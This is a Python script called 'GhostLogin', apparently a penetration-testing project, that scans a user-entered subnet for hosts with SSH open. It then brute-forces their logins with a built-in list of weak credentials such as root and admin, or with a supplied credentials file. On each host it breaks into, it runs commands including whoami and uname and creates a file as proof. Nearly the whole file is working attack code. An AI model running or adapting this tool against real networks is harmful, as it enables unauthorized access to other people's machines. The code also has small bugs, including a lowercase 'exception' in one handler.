import socket
import subprocess
import ipaddress
import sys
import paramiko
import os
import time
import logging
logging.getLogger("paramiko").setLevel(logging.CRITICAL)
subprocess.run(["clear"], check=True)
AQUA = "\033[96m"
BOLD = "\033[1m"
RESET = "\033[0m"

print(AQUA + BOLD, end="")
logo = f"""
╔══════════════════════════════════════════════════════════════════════════════════════╗
║                                                                                      ║
║   ██████╗ ██╗  ██╗ ██████╗ ███████╗████████╗██╗      ██████╗  ██████╗ ██╗███╗   ██╗  ║
║  ██╔════╝ ██║  ██║██╔═══██╗██╔════╝╚══██╔══╝██║     ██╔═══██╗██╔════╝ ██║████╗  ██║  ║
║  ██║  ███╗███████║██║   ██║███████╗   ██║   ██║     ██║   ██║██║  ███╗██║██╔██╗ ██║  ║
║  ██║   ██║██╔══██║██║   ██║╚════██║   ██║   ██║     ██║   ██║██║   ██║██║██║╚██╗██║  ║
║  ╚██████╔╝██║  ██║╚██████╔╝███████║   ██║   ███████╗╚██████╔╝╚██████╔╝██║██║ ╚████║  ║
║                                                                                      ║
║                    Automated SSH exposure and attack                                 ║
║                               By: Rotem Bacal                                        ║
║                                                                                      ║
╚══════════════════════════════════════════════════════════════════════════════════════╝
"""
print(logo)

input("[*] Press enter to continue... ")
subprocess.run(["clear"], check=True)

print("[*] Enter an IP range subnet to scan.\n\n[!] format to use: X.X.X.X/YY\n\n[!] all octets must be between 0-255 and CIDR between 0-32.")
print()
while True:
	ip_range = input("[*] Enter the IP range: ").strip()
	print()
	if ip_range:
		try:
			validation = ipaddress.ip_network(ip_range, strict=False)
			print(f"[+] Using IP range: {validation}")
			break
		except ValueError:
			print("[-] You entered an invalid IP range, please try again.")
			print()
	else:
		print("[-] Please enter the IP range.")
		print()	
print()
input("[*] Press enter to continue... ")
subprocess.run(["clear"], check=True)

def running_ssh_detection(hosts, network):
	print(f"-+-+-+- Scanning for SSH Services -+-+-+-\n\nPerforming network scan on {network} subnet for hosts running SSH service over port 22.\n")
	s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
	try:
		s.connect(("8.8.8.8", 53))
		my_ip = s.getsockname()[0]
	except Exception:
		print("[-] No network connection detected. exiting.")
		print()
		sys.exit(1)
	finally:
		s.close()
	running_ssh = []
	for ip in hosts:
		ip_str = str(ip)
		if ip_str == my_ip:
			continue
		check_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
		check_sock.settimeout(1.0)
		try:
			result = check_sock.connect_ex((ip_str, 22))
			if result == 0:
				running_ssh.append(ip_str)
		except Exception:
			pass
		finally:
			check_sock.close()
	return running_ssh	
scanning = running_ssh_detection(validation.hosts(), validation)
print("[*] Hosts running SSH service:")
for i in scanning:
	print(i)
print()
input("[*] Press enter to continue... ")
subprocess.run(["clear"], check=True)

def default_list():
	users = ["root", "admin", "kali", "administrator", "user"]
	passwords = ["kali", "admin123", "password", "1234567aA", "abc123", "secret",]
	return users, passwords
       
def personal_list():
	while True:
		print("[*] Enter the full path to your credentials list, formatted as the following: user:password")
		print()
		filepath = input("[*] Enter the path to your credentials file: ").strip()
		print()
		if os.path.exists(filepath):
			users = []
			passwords = []
			with open(filepath, 'r') as file:
				for line in file:
					line = line.strip()
					if ":" in line:
						user, password = line.split(":", 1)
						users.append(user)
						passwords.append(password)
			if not users:
				print("[-] File found but no valid user:password lines detected.")
				print()
				continue
			return list(set(users)), list(set(passwords))
		else:
			print("[-] file not found, please try again.")
			print()
			
def ssh_brute_force(target_ips, users, passwords):
	print(f"-+-+-+ Executing Brute Force Attack -+-+-+\n")
	compromised_hosts = {}
	for ip in target_ips:
		print(f"[*] Target: {ip}")
		host_compromised = False
		for user in users:
			if host_compromised: # checks if a host is already compromised
				break
			for passwd in passwords:
				print(f"    [~] Attempting -> {user}:{passwd}          ", end="\r")
				time.sleep(0.05)
				ssh_client = paramiko.SSHClient()
				ssh_client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
				try:
					ssh_client.connect(hostname=ip, username=user, password=passwd, timeout=2.5)
					print()
					print(f"\n[+] SUCCESS! Host: {ip} | User: {user} | Password: {passwd}")
					compromised_hosts[ip] = {"user": user, "password": passwd}
					host_compromised = True
					break
				except paramiko.AuthenticationException:
					ssh_client.close()
				except (paramiko.SSHException, socket.timeout, EOFError) as e:
					ssh_client.close()
					error_msg = str(e).lower()
					if "banner" in error_msg or "read" in error_msg:
						print()
						print(f"\n[!] Connection issue/Banner error on {ip}. Host might be blocking us or rate-limiting.")
						host_compromised = True
						break
				except Exception:
					ssh_client.close()
		if not host_compromised:
			print(f"[-] Could not find valid credentials for {ip}")
		print()
	return compromised_hosts

def execute_post_exploitation(compromised_hosts):
	if not compromised_hosts:
		print("[-] No compromised hosts available for post-exploitation.")
		return
	print(f"-+-+-+ Starting Post-Exploitation / Reconnaissance -+-+-+\n")
	for ip, info in compromised_hosts.items():
		print(f"[*] Executing commands on compromised host: {ip}")
		client = paramiko.SSHClient()
		client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
		try:
			client.connect(hostname=ip, username=info["user"], password=info["password"], timeout=5.0)
			commands = ["whoami", "hostname", "uname -a", "touch .poc", "ls -la .poc"]
			for cmd in commands:
				print(f"    [>] Running command: {cmd}")
				try:
					stdin, stdout, stderr = client.exec_command(cmd, timeout=3.0)
					output = stdout.read().decode().strip()
					error = stderr.read().decode().strip()
					if output:
						print(f"    [Output]: {output}")
					if error:
						print(f"    [Error]: {error}")
				except exception as e:
					print(f"    [-] Failed to execute command '{cmd}': {e}")
			client.close()
		except Exception as e:
			print(f"[-] Failed to establish post-exploitation session to {ip}: {e}")
		print()

if not scanning:
	print("[-] No hosts running SSH were detected. Exiting script.")
	print(RESET, end="")
	sys.exit(0)
	
while True:
	print("-+-+-+ Credential Brute Forcing -+-+-+")
	print()
	print("[*] a brute force attack will be performed on detected hosts running SSH service for weak credentials detection.")
	print()
	print("[*] Please choose your credentials list option:")
	print("    [y] Provide your own personal list file.")
	print("    [n] Use the default built-in list.")
	print()
	choice = input("[*] Enter your choice (y/n): ").strip().lower()
	print()
	if choice == "y":
		users_list, passwords_list = personal_list()
		break
	elif choice == "n":
		users_list, passwords_list = default_list()
		break
	else:
		print("[-] Invalid choice. please enter 'y' or 'n'.\n")
subprocess.run(["clear"], check=True)

successful_logins = ssh_brute_force(scanning, users_list, passwords_list)	

execute_post_exploitation(successful_logins)

print(RESET, end="")

